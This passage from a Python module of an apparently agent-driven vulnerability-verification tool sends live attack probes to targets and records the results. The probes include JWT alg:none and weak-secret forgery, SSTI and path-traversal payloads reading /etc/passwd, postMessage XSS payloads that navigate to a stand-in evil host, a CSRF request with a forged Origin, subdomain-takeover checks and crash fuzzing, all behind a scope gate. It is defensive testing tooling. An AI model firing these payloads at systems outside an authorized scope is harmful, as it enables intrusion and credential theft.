        body_text = obs.get("body") or ""
        hit_name, hit_quote = "", ""
        for name, pattern in _SECRET_PATTERNS:
            m = re.search(pattern, body_text)
            if m:
                # Ignore obvious placeholders and short redacted values.
                val = m.group(0)
                if "REDACTED" in val.upper() or "EXAMPLE" in val.upper() or "CHANGEME" in val.upper():
                    continue
                if name == "password_assignment" and len(m.group(1)) < 8:
                    continue
                hit_name, hit_quote = name, _quote(body_text, val)
                break
        if not hit_name and obs.get("status") == 200:
            low = body_text.lower()
            if "index of /" in low and "<a href=" in low:
                hit_name, hit_quote = "directory_listing", "Index of /"
            elif "traceback (most recent call last)" in low or "stack trace:" in low:
                hit_name, hit_quote = "stack_trace", _quote(body_text, "Traceback (most recent call last)") or _quote(body_text, "stack trace:")
            elif '"swagger"' in low or '"openapi"' in low:
                hit_name, hit_quote = "api_spec", _quote(body_text, "swagger") or _quote(body_text, "openapi")
        passed = bool(hit_name) and obs.get("status") == 200 and ctrl_status in (403, 404, 410, 0)
        checks.append(_probe_record(f"info:{path}", "GET", p_url, obs, passed=passed,
                                    note=f"{hit_name or 'no sensitive content'} control={ctrl_status}"))
        if passed:
            evidence.append(hit_quote or hit_name)
            poe = 3 if hit_name in ("private_key", "aws_access_key", "aws_secret", "connection_string", "password_assignment", "jwt") else 2
            return {
                "verdict": "confirmed", "confidence": "high" if poe >= 3 else "medium", "poe_level": poe,
                "reason": f"information disclosure at {path}: {hit_name}",
                "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": _unique(evidence),
            }
    return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
            "reason": "no sensitive file/spec/stack-trace disclosure found against a 404 control",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


def resolve_cname(host: str) -> list[str]:
    host = (host or "").strip().lower().rstrip(".")
    if not host:
        return []
    chain: list[str] = []
    try:
        import dns.resolver  # type: ignore

        cur = host
        for _ in range(8):
            try:
                ans = dns.resolver.resolve(cur, "CNAME", lifetime=4)
                target = str(ans[0].target).rstrip(".")
            except Exception:
                break
            if not target or target in chain:
                break
            chain.append(target)
            cur = target
        return chain
    except Exception:
        pass
    # Fallback: canonical name/aliases from the resolver.
    try:
        canon, aliases, _ips = socket.gethostbyname_ex(host)
        for a in aliases:
            if a and a.rstrip(".") != host:
                chain.append(a.rstrip("."))
        if canon and canon.rstrip(".") != host:
            chain.insert(0, canon.rstrip("."))
    except Exception:
        pass
    return _unique(chain)


async def check_subdomain_takeover(project_id: int, host: str, options: dict | None = None) -> dict[str, Any]:
    """Deterministic dangling-CNAME + provider-signature takeover check."""
    options = options or {}
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    evidence: list[str] = []
    chain = resolve_cname(host)
    target = (chain[-1] if chain else host).lower()
    provider, signatures = "", ()
    for suffix, sigs in _TAKEOVER_PROVIDERS:
        if target.endswith(suffix) or host.endswith(suffix):
            provider, signatures = suffix, sigs
            break
    checks.append(_check("dns-cname-chain", bool(chain) or bool(provider),
                         f"chain={chain or ['(no CNAME)']} provider={provider or '(none)'}"))
    if not provider:
        return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
                "reason": f"no known takeover-prone provider in CNAME chain {chain or '(none)'}",
                "checks": checks, "exchange_ids": [], "evidence": []}
    sign_text = ""
    for scheme in ("https", "http"):
        url = f"{scheme}://{host}/"
        obs = await _send(project_id, url, "GET", None, "", timeout=10.0)
        if obs.get("exchange_id"):
            exchange_ids.append(obs["exchange_id"])
        low = (obs.get("body") or "").lower()
        match = next((s for s in signatures if s in low), "")
        checks.append(_probe_record(f"takeover-fetch:{scheme}", "GET", url, obs, passed=bool(match),
                                    note=f"provider signature={match!r}"))
        if match:
            sign_text = _quote(obs.get("body") or "", match) or match
            evidence.append(f"CNAME: {' -> '.join(chain) or host}")
            evidence.append(sign_text)
            return {
                "verdict": "confirmed", "confidence": "high", "poe_level": 3,
                "reason": f"subdomain takeover: dangling {provider} CNAME with unclaimed-provider page ({match!r})",
                "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": _unique(evidence),
            }
    return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
            "reason": f"dangling {provider} CNAME but no provider unclaimed signature observed (may be claimed/redirected)",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


async def _verify_takeover(project_id: int, url: str, method: str, headers: dict, body: str,
                           params: list[str], options: dict) -> dict[str, Any]:
    host = urlparse(url).hostname or ""
    res = await check_subdomain_takeover(project_id, host, options)
    # Include the generic probes already run by the takeover helper.
    return res


def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _sign_hs256(header: dict, payload: dict, secret: bytes) -> str:
    h = _b64url(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(secret, f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url(sig)}"


async def _verify_jwt(project_id: int, url: str, method: str, headers: dict, body: str,
                      params: list[str], options: dict) -> dict[str, Any]:
    token = _header_value(headers, "authorization").replace("Bearer ", "").strip()
    if not token or token.count(".") != 2:
        return {"verdict": "blocked", "confidence": "low", "poe_level": 0,
                "reason": "no Bearer JWT supplied in headers (pass Authorization: Bearer <token>)",
                "checks": [], "exchange_ids": [], "evidence": []}
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    try:
        header_b64, payload_b64, _sig = token.split(".")
        header = json.loads(base64.urlsafe_b64decode(header_b64 + "=" * (-len(header_b64) % 4)))
        payload = json.loads(base64.urlsafe_b64decode(payload_b64 + "=" * (-len(payload_b64) % 4)))
    except Exception as ex:
        return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
                "reason": f"token is not a decodable JWT: {ex}", "checks": [], "exchange_ids": [], "evidence": []}
    baseline = await _send(project_id, url, method, {**headers, "Authorization": f"Bearer {token}"}, body)
    exchange_ids.append(baseline.get("exchange_id") or 0)
    checks.append(_probe_record("jwt-baseline", method, url, baseline, passed=baseline.get("status") in (200, 201)))
    if baseline.get("status") not in (200, 201):
        return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
                "reason": f"baseline JWT request returned HTTP {baseline.get('status')}",
                "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}
    # alg:none variants.
    for none_header in ({"alg": "none", "typ": "JWT"}, {"alg": "None", "typ": "JWT"}, {"alg": "NONE", "typ": "JWT"}):
        forged = f"{_b64url(json.dumps(none_header, separators=(',', ':')).encode())}.{payload_b64}."
        obs = await _send(project_id, url, method, {**headers, "Authorization": f"Bearer {forged}"}, body)
        exchange_ids.append(obs.get("exchange_id") or 0)
        ok = obs.get("status") in (200, 201) and _similarity(baseline.get("body") or "", obs.get("body") or "") >= 0.9
        checks.append(_probe_record(f"jwt-alg:{none_header['alg']}", method, url, obs, passed=ok))
        if ok:
            return {"verdict": "confirmed", "confidence": "high", "poe_level": 3,
                    "reason": f"JWT signature bypass: alg={none_header['alg']} token accepted with the same protected data",
                    "checks": checks, "exchange_ids": [e for e in exchange_ids if e],
                    "evidence": [_quote(obs.get("body") or "", (baseline.get("body") or "")[:40])] if baseline.get("body") else []}
    # Weak HMAC secrets.
    weak_secrets = [b"secret", b"password", b"changeme", b"jwt", b"test", b"123456", b"admin", b"key", b"supersecret"]
    for secret in weak_secrets:
        forged = _sign_hs256({"alg": "HS256", "typ": "JWT"}, payload, secret)
        obs = await _send(project_id, url, method, {**headers, "Authorization": f"Bearer {forged}"}, body)
        exchange_ids.append(obs.get("exchange_id") or 0)
        ok = obs.get("status") in (200, 201) and _similarity(baseline.get("body") or "", obs.get("body") or "") >= 0.9
        checks.append(_probe_record("jwt-weak-secret", method, url, obs, passed=ok, note=f"secret={secret.decode()!r}"))
        if ok:
            return {"verdict": "confirmed", "confidence": "high", "poe_level": 3,
                    "reason": f"JWT weak HMAC secret accepted: {secret.decode()!r}",
                    "checks": checks, "exchange_ids": [e for e in exchange_ids if e],
                    "evidence": [_quote(obs.get("body") or "", (baseline.get("body") or "")[:40])] if baseline.get("body") else []}
    return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
            "reason": "JWT forging (alg:none and weak HMAC secrets) was rejected",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


async def _verify_ssti(project_id: int, url: str, method: str, headers: dict, body: str,
                       params: list[str], options: dict) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    payloads = ["${7*7}", "{{7*7}}", "<%= 7*7 %>", "#{7*7}", "${7*'7'}"]
    for param in params[:4]:
        base = await _send(project_id, *_inject(url, method, body, param, "7*7"))
        exchange_ids.append(base.get("exchange_id") or 0)
        base_has_49 = "49" in (base.get("body") or "")
        for payload in payloads:
            p_url, p_body = _inject(url, method, body, param, payload)
            obs = await _send(project_id, p_url, method, headers, p_body)
            exchange_ids.append(obs.get("exchange_id") or 0)
            low = obs.get("body") or ""
            hit = "49" in low and not base_has_49 and "7*7" not in low
            checks.append(_probe_record(f"ssti:{param}", method, p_url, obs, passed=hit,
                                        note=f"payload={payload!r} evaluated={'yes' if hit else 'no'}"))
            if hit:
                return {"verdict": "confirmed", "confidence": "high", "poe_level": 3,
                        "reason": f"SSTI: {payload!r} evaluated to 49 on '{param}'",
                        "checks": checks, "exchange_ids": [e for e in exchange_ids if e],
                        "evidence": [_quote(low, "49")]}
    return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
            "reason": "no template expression evaluated across tested parameters",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


async def _verify_traversal(project_id: int, url: str, method: str, headers: dict, body: str,
                            params: list[str], options: dict) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    payloads = ["../../../../etc/passwd", "..\\..\\..\\..\\windows\\win.ini", "....//....//....//etc/passwd"]
    for param in params[:4]:
        for payload in payloads:
            p_url, p_body = _inject(url, method, body, param, payload)
            obs = await _send(project_id, p_url, method, headers, p_body)
            exchange_ids.append(obs.get("exchange_id") or 0)
            low = obs.get("body") or ""
            hit = "root:x:0:0" in low or "[extensions]" in low.lower() or "for 16-bit app support" in low.lower()
            checks.append(_probe_record(f"traversal:{param}", method, p_url, obs, passed=hit,
                                        note=f"payload={payload!r}"))
            if hit:
                needle = "root:x:0:0" if "root:x:0:0" in low else ("[extensions]" if "[extensions]" in low.lower() else "for 16-bit app support")
                return {"verdict": "confirmed", "confidence": "high", "poe_level": 3,
                        "reason": f"path traversal: '{param}' returned local file content",
                        "checks": checks, "exchange_ids": [e for e in exchange_ids if e],
                        "evidence": [_quote(low, needle)]}
    return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
            "reason": "no local-file content returned across traversal payloads",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


async def _verify_postmessage(project_id: int, url: str, method: str, headers: dict, body: str,
                              params: list[str], options: dict) -> dict[str, Any]:
    mark = "PM" + secrets.token_hex(4)
    messages = options.get("messages") or [
        {"type": "hackbot_pm", "html": f"<img src=x onerror=\"window.__hackbot_xss_probe='{mark}'\">"},
        {"type": "hackbot_pm", "url": f"javascript:window.__hackbot_xss_probe='{mark}'"},
        f"<img src=x onerror=\"window.__hackbot_xss_probe='{mark}'\">",
        {"action": "navigate", "url": f"https://evil-{mark.lower()}.example/"},
    ]
    try:
        res = await asyncio.to_thread(
            probe_postmessage, url, messages, headers=headers,
            wait_ms=int(options.get("postmessage_wait_ms") or 1500),
            timeout_ms=int(options.get("browser_timeout_ms") or 15000),
        )
    except BrowserUnavailable as ex:
        return {"verdict": "blocked", "confidence": "low", "poe_level": 0,
                "reason": f"browser unavailable: {ex}", "checks": [], "exchange_ids": [], "evidence": []}
    except Exception as ex:
        return {"verdict": "blocked", "confidence": "low", "poe_level": 0,
                "reason": f"browser harness error: {type(ex).__name__}: {ex}",
                "checks": [], "exchange_ids": [], "evidence": []}
    checks = [_check("postmessage-delivery", bool(res.get("delivered_count")),
                     f"delivered={res.get('delivered_count')}"),
              _check("postmessage-side-effect", bool(res.get("executed")),
                     f"signal={res.get('signal')}", dialogs=res.get("dialogs", [])[:5])]
    if res.get("executed"):
        return {"verdict": "confirmed", "confidence": "high", "poe_level": 3,
                "reason": f"postMessage handler produced an exploitable side effect ({res.get('signal')})",
                "checks": checks, "exchange_ids": [],
                "evidence": [json.dumps(res.get("signal")), *(r for r in res.get("dialogs", [])[:3])]}
    return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
            "reason": "postMessage payloads were delivered but no execution/navigation side effect was observed",
            "checks": checks, "exchange_ids": [], "evidence": []}


async def _verify_memory(project_id: int, url: str, method: str, headers: dict, body: str,
                         params: list[str], options: dict) -> dict[str, Any]:
    binary = str(options.get("binary") or options.get("binary_path") or "")
    argv_template = options.get("argv") or []
    payloads = options.get("payloads") or []
    if not binary or not argv_template:
        return {"verdict": "blocked", "confidence": "low", "poe_level": 0,
                "reason": "memory-corruption verification requires options.binary (or binary_path) and options.argv (use {{input}} for the payload file)",
                "checks": [], "exchange_ids": [], "evidence": []}
    work = Path("artifacts") / "verify" / f"mem-{uuid.uuid4().hex[:8]}"
    work.mkdir(parents=True, exist_ok=True)
    checks: list[dict[str, Any]] = []
    evidence: list[str] = []

    def _run(payload: bytes, tag: str) -> dict[str, Any]:
        path = work / f"input-{tag}.bin"
        path.write_bytes(payload)
        argv = []
        for a in argv_template:
            argv.append(str(a).replace("{{binary}}", binary).replace("{{input}}", str(path)))
        if not any("{{binary}}" in str(a) for a in argv_template):
            argv.insert(0, binary)
        return sandbox_run(argv, timeout_s=float(options.get("timeout_s") or 30))

    def _crash(res: dict[str, Any]) -> tuple[bool, str]:
        rc = int(res.get("returncode") or 0)
        out = f"{res.get('stdout') or ''}\n{res.get('stderr') or ''}"
        sigs = [
            "AddressSanitizer", "heap-buffer-overflow", "stack-buffer-overflow", "use-after-free",
            "SEGV on unknown address", "runtime error:", "UndefinedBehaviorSanitizer", "stack smashing detected",
            "*** stack smashing", "EXCEPTION_ACCESS_VIOLATION", "free(): invalid pointer",
        ]
        sig = next((s for s in sigs if s.lower() in out.lower()), "")
        win_crash = rc in (3221225477, 3221226505, 3221225725)  # access violation / stack overrun / stack overflow
        posix_crash = rc < 0
        return bool(sig or win_crash or posix_crash), (sig or f"exit={rc}")

    control = _run(b"AAAA" * 4, "control")
    control_crash, control_detail = _crash(control)
    checks.append(_check("control-input", not control_crash, f"control {control_detail}"))
    if control_crash:
        return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
                "reason": f"control input already crashes ({control_detail}); cannot attribute a crash to the payload",
                "checks": checks, "exchange_ids": [], "evidence": []}
    for idx, payload in enumerate(payloads[:8] or [b"../../../../etc/passwd", b"%s" * 200, b"A" * 4096]):
        if isinstance(payload, str):
            raw = payload.encode("utf-8", "replace")
        elif isinstance(payload, dict) and payload.get("hex"):
            raw = bytes.fromhex(str(payload["hex"]))
        else:
            raw = bytes(payload)
        first = _run(raw, f"{idx}-a")
        second = _run(raw, f"{idx}-b")
        c1, d1 = _crash(first)
        c2, d2 = _crash(second)
        checks.append(_check(f"payload-{idx}", c1 and c2,
                             f"run1={d1} run2={d2}",
                             stderr=(first.get("stderr") or "")[:400]))
        if c1 and c2:
            evidence.append((first.get("stderr") or first.get("stdout") or d1)[:800])
            return {"verdict": "confirmed", "confidence": "high", "poe_level": 3,
                    "reason": f"memory-corruption crash reproduced twice ({d1}); control input exited clean",
                    "checks": checks, "exchange_ids": [], "evidence": evidence}
    return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
            "reason": "no reproducible crash with the supplied payload corpus",
            "checks": checks, "exchange_ids": [], "evidence": []}


async def _verify_csrf(project_id: int, url: str, method: str, headers: dict, body: str,
                       params: list[str], options: dict) -> dict[str, Any]:
    if method.upper() not in ("POST", "PUT", "PATCH", "DELETE"):
        return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
                "reason": "CSRF applies to state-changing methods (POST/PUT/PATCH/DELETE)",
                "checks": [], "exchange_ids": [], "evidence": []}
    if not options.get("allow_state_change"):
        return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
                "reason": "state-changing CSRF proof is gated: pass options.allow_state_change=true and options.readback_url",
                "checks": [], "exchange_ids": [], "evidence": []}
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    forged = {**headers, "Origin": "https://evil.example", "Referer": "https://evil.example/"}
    obs = await _send(project_id, url, method, forged, body)
    exchange_ids.append(obs.get("exchange_id") or 0)
    accepted = obs.get("status") in (200, 201, 202, 204, 302, 303)
    checks.append(_probe_record("csrf-cross-origin", method, url, obs, passed=accepted,
                                note=f"status={obs.get('status')}"))
    readback = str(options.get("readback_url") or "")
    changed = False
    if accepted and readback:
        rb = await _send(project_id, readback, "GET", _strip_auth(headers), "")
        exchange_ids.append(rb.get("exchange_id") or 0)
        changed = str(options.get("readback_marker") or "") in (rb.get("body") or "")
        checks.append(_probe_record("csrf-state-readback", "GET", readback, rb, passed=changed))
    if accepted and (changed or not readback):
        return {"verdict": "confirmed" if changed else "inconclusive",
                "confidence": "high" if changed else "low", "poe_level": 3 if changed else 1,
                "reason": "cross-origin state-changing request accepted without a CSRF token"
                          + (" and state change verified" if changed else "; state change not verified"),
                "checks": checks, "exchange_ids": [e for e in exchange_ids if e],
                "evidence": [_body_excerpt(obs.get("body") or "")] if changed else []}
    return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
            "reason": f"cross-origin request rejected (HTTP {obs.get('status')})",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


async def _verify_misconfig(project_id: int, url: str, method: str, headers: dict, body: str,
                            params: list[str], options: dict) -> dict[str, Any]:
    obs = await _send(project_id, url, method, headers, body)
    h = obs.get("headers", {})
    checks = [
        _check("hsts", bool(h.get("strict-transport-security")), "Strict-Transport-Security"),
        _check("csp", bool(h.get("content-security-policy")), "Content-Security-Policy"),
        _check("x-frame-options", bool(h.get("x-frame-options") or h.get("content-security-policy")), "frame protection"),
        _check("x-content-type-options", h.get("x-content-type-options", "").lower() == "nosniff", "nosniff"),
        _check("server-banner", not bool(h.get("server")), f"Server={h.get('server', '')!r}"),
        _check("powered-by", not bool(h.get("x-powered-by")), f"X-Powered-By={h.get('x-powered-by', '')!r}"),
    ]
    missing = [c["name"] for c in checks if c["passed"] is False]
    return {"verdict": "inconclusive", "confidence": "low", "poe_level": 1 if missing else 0,
            "reason": f"missing security headers: {', '.join(missing) or 'none'} (low-impact; report only if chained)",
            "checks": checks, "exchange_ids": [obs.get("exchange_id") or 0], "evidence": []}


async def _verify_generic(project_id: int, url: str, method: str, headers: dict, body: str,
                          params: list[str], options: dict) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    baseline = await _send(project_id, url, method, headers, body)
    exchange_ids.append(baseline.get("exchange_id") or 0)
    marker = "hbprobe" + secrets.token_hex(4)
    anomalies = 0
    for param in params[:4]:
        p_url, p_body = _inject(url, method, body, param, marker)
        obs = await _send(project_id, p_url, method, headers, p_body)
        exchange_ids.append(obs.get("exchange_id") or 0)
        sim = _similarity(baseline.get("body") or "", obs.get("body") or "")
        reflected = marker in (obs.get("body") or "")
        anomaly = obs.get("status") != baseline.get("status") or sim < 0.9 or reflected
        anomalies += 1 if anomaly else 0
        checks.append(_probe_record(f"generic:{param}", method, p_url, obs, passed=anomaly,
                                    note=f"similarity={sim:.3f} reflected={reflected}"))
    return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
            "reason": f"class has no deterministic verifier; {anomalies} surface anomaly/anomalies recorded (needs a class-specific plan)",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


# ---------------------------------------------------------------------------
# Orchestration + persistence
# ---------------------------------------------------------------------------
async def verify_vulnerability(
    project_id: int,
    *,
    vuln_class: str = "",
    target_url: str = "",
    method: str = "GET",
    headers: dict[str, str] | None = None,
    body: str = "",
    params: dict[str, Any] | None = None,
    endpoint_id: int | None = None,
    hypothesis_id: int | None = None,
    options: dict[str, Any] | None = None,
    persist: bool = True,
    auto_confirm: bool = True,
) -> dict[str, Any]:
    """Run the deterministic verifier for ``vuln_class`` and persist the result."""
    started = time.monotonic()
    options = dict(options or {})
    if isinstance(params, dict) and params:
        options.setdefault("explicit_params", params)

    url, ep_method, _path = _endpoint_target(project_id, endpoint_id)
    if target_url:
        url = target_url
    if not url:
        url = _primary_target(project_id)
    if not method or method.upper() == "GET":
        method = ep_method or method or "GET"
    if not url:
        return _finish(project_id, vuln_class, "", method, "blocked", "low", 0,
                       "no target URL/endpoint/asset available", [], [], [], "", 0,
                       started, persist, hypothesis_id, endpoint_id, auto_confirm,
                       error="no-target")

    with get_db_session() as s:
        decision, rule = evaluate_scope(s, project_id, url)
        if decision != "allowed":
            return _finish(project_id, vuln_class, url, method, "blocked", "low", 0,
                           f"target blocked by scope engine ({rule})", [], [], [], "", 0,
                           started, persist, hypothesis_id, endpoint_id, auto_confirm,
                           error=f"scope-blocked:{rule}")

    # Fill in class/endpoint from the hypothesis when omitted.
    if hypothesis_id:
        with get_db_session() as s:
            h = s.get(Hypothesis, hypothesis_id)
            if h:
                vuln_class = vuln_class or h.category or ""
                if not endpoint_id and h.endpoint_id:
                    endpoint_id = h.endpoint_id
                if not headers and _header_value(headers, "authorization") == "":
                    pass

    norm = normalize_class(vuln_class)
    explicit = options.get("explicit_params") or None
    param_names = _extract_params(url, body, explicit, endpoint_id)

    async def dispatch() -> dict[str, Any]:
        if "xss" in norm:
            return await _verify_xss(project_id, url, method, headers or {}, body, param_names, options)
        if "sql" in norm or "injection" in norm and "sqli" in norm:
            return await _verify_sqli(project_id, url, method, headers or {}, body, param_names, options)
        if "idor" in norm or "bola" in norm or "access control" in norm or "broken object" in norm:
            return await _verify_idor(project_id, url, method, headers or {}, body, param_names, options)
        if "cors" in norm:
            return await _verify_cors(project_id, url, method, headers or {}, body, param_names, options)
        if "open redirect" in norm or ("redirect" in norm and "open" in norm):
            return await _verify_open_redirect(project_id, url, method, headers or {}, body, param_names, options)
        if "ssrf" in norm or "xxe" in norm or "blind" in norm or "rce" in norm or "command injection" in norm:
            return await _verify_ssrf(project_id, url, method, headers or {}, body, param_names, options, hypothesis_id)
        if "subdomain" in norm or "takeover" in norm or "dangling" in norm:
            return await _verify_takeover(project_id, url, method, headers or {}, body, param_names, options)
        if "info" in norm or "disclosure" in norm or "exposure" in norm or "leak" in norm:
            return await _verify_info_disclosure(project_id, url, method, headers or {}, body, param_names, options)
        if "jwt" in norm or "token" in norm and "jwt" in norm:
            return await _verify_jwt(project_id, url, method, headers or {}, body, param_names, options)
        if "ssti" in norm or "template" in norm:
            return await _verify_ssti(project_id, url, method, headers or {}, body, param_names, options)
        if "traversal" in norm or "path" in norm and "traversal" in norm or "lfi" in norm:
            return await _verify_traversal(project_id, url, method, headers or {}, body, param_names, options)
        if "postmessage" in norm or "dom" in norm or "client" in norm:
            return await _verify_postmessage(project_id, url, method, headers or {}, body, param_names, options)
        if "memory" in norm or "corruption" in norm or "buffer" in norm or "crash" in norm:
            return await _verify_memory(project_id, url, method, headers or {}, body, param_names, options)
        if "csrf" in norm:
            return await _verify_csrf(project_id, url, method, headers or {}, body, param_names, options)
        if "misconfig" in norm or "header" in norm:
            return await _verify_misconfig(project_id, url, method, headers or {}, body, param_names, options)
        if "auth" in norm or "session" in norm:
            return await _verify_idor(project_id, url, method, headers or {}, body, param_names, options)
        return await _verify_generic(project_id, url, method, headers or {}, body, param_names, options)

    try:
        res = await dispatch()
    except Exception as ex:
        res = {"verdict": "blocked", "confidence": "low", "poe_level": 0,
               "reason": f"verifier error: {type(ex).__name__}: {ex}", "checks": [],
               "exchange_ids": [], "evidence": [], "error": str(ex)}

    return _finish(
        project_id, vuln_class, url, method,
        str(res.get("verdict") or "inconclusive"),
        str(res.get("confidence") or "low"),
        int(res.get("poe_level") or 0),
        str(res.get("reason") or ""),
        list(res.get("checks") or []),
        list(res.get("exchange_ids") or []),
        list(res.get("evidence") or []),
        str(res.get("oob_token") or ""),
        int((time.monotonic() - started) * 1000),
        started, persist, hypothesis_id, endpoint_id, auto_confirm,
        error=str(res.get("error") or ""),
    )


def _finish(
    project_id: int, vuln_class: str, url: str, method: str,
    verdict: str, confidence: str, poe: int, reason: str,
    checks: list, exchange_ids: list, evidence: list, oob_token: str,
    duration_ms: int, started: float, persist: bool,
    hypothesis_id: int | None, endpoint_id: int | None, auto_confirm: bool,
    error: str = "",
) -> dict[str, Any]:
    exchange_ids = [int(e) for e in exchange_ids if e]
    evidence = [str(e)[:2000] for e in evidence if e]
    run_id = None
    status = "inconclusive"
    verification_status = "not_assessed"
    if verdict == "confirmed":
        status = "confirmed" if auto_confirm else "testing"
        verification_status = "verified"
    elif verdict == "rejected":
        status = "rejected"
        verification_status = "false_positive"
    elif verdict == "blocked":
        verification_status = "blocked"

    if persist:
        try:
            with get_db_session() as s:
                run = VerificationRun(
                    project_id=project_id,
                    hypothesis_id=hypothesis_id,
                    endpoint_id=endpoint_id,
                    vuln_class=vuln_class[:120],
                    target_url=url[:2000],
                    method=method.upper(),
                    verdict=verdict,
                    confidence=confidence,
                    poe_level=max(0, min(int(poe), 4)),
                    reason=reason[:4000],
                    checks_json=json.dumps(checks, default=str)[:200000],
                    exchange_ids_json=json.dumps(exchange_ids),
                    evidence_json=json.dumps(evidence)[:100000],
                    oob_token=oob_token,
                    duration_ms=duration_ms,
                    error=error[:2000],
                    finished_at=datetime.now(timezone.utc),
                )
                s.add(run)
                s.commit()
                s.refresh(run)
                run_id = run.id

                if hypothesis_id:
                    h = s.get(Hypothesis, hypothesis_id)
                    if h:
                        h.verification_status = verification_status
                        h.verification_note = reason[:2000]
                        h.verification_run_id = run_id
                        if verdict in ("confirmed", "rejected", "inconclusive"):
                            h.status = status
                        if verdict == "confirmed":
                            h.poe_level = "verified" if poe >= 3 else ("strong" if poe >= 2 else "weak")
                        h.updated_at = datetime.now(timezone.utc)
                        s.add(h)
                        s.add(Evidence(
                            hypothesis_id=hypothesis_id,
                            kind="agent-verification",
                            artifact_ref=(
                                f"[VerifyRun #{run_id}: {verdict.upper()} POE-L{poe} {confidence}] {reason}\n"
                                f"{method.upper()} {url}\nexchanges={exchange_ids[:20]}"
                            )[:2000],
                            supports=(verdict == "confirmed"),
                            redaction_status="redacted",
                        ))
                        if verdict == "confirmed":
                            existing = s.exec(select(Finding).where(Finding.hypothesis_id == hypothesis_id)).first()
                            if not existing:
                                severity = "high" if poe >= 3 else "medium"
                                s.add(Finding(hypothesis_id=hypothesis_id, severity=severity,
                                              impact=reason[:500], review_status="draft"))
                            # Bind every producing exchange as immutable proof traffic.
                            try:
                                from backend.app.evidence.poe import bind_snapshot_to_hypothesis, create_traffic_snapshot

                                for eid in exchange_ids[:6]:
                                    exch = s.get(Exchange, eid)
                                    if not exch:
                                        continue
                                    ep = s.get(Endpoint, exch.endpoint_id)
                                    asset = s.get(Asset, ep.asset_id) if ep else None
                                    snap_url = (
                                        f"{asset.scheme}://{asset.host}{ep.raw_path_example or ep.path_template}"
                                        if asset and ep else url
                                    )
                                    snap = create_traffic_snapshot(s, project_id, exch, url=snap_url,
                                                                   method=ep.method if ep else method)
                                    bind_snapshot_to_hypothesis(s, hypothesis_id, snap.id, role="proof",
                                                                note=f"verify-run:{run_id}")
                            except Exception:
                                pass
                        s.commit()
        except Exception as ex:
            error = error or f"persist-error:{type(ex).__name__}: {ex}"

    return {
        "run_id": run_id,
        "project_id": project_id,
        "hypothesis_id": hypothesis_id,
        "endpoint_id": endpoint_id,
        "vuln_class": vuln_class,
        "target_url": url,
        "method": method.upper(),
        "verdict": verdict,
        "confidence": confidence,
        "poe_level": max(0, min(int(poe), 4)),
        "reason": reason,
        "checks": checks,
        "exchange_ids": exchange_ids,
        "evidence": evidence,
        "oob_token": oob_token,
        "duration_ms": duration_ms,
        "status": status,
        "verification_status": verification_status,
        "error": error,
    }
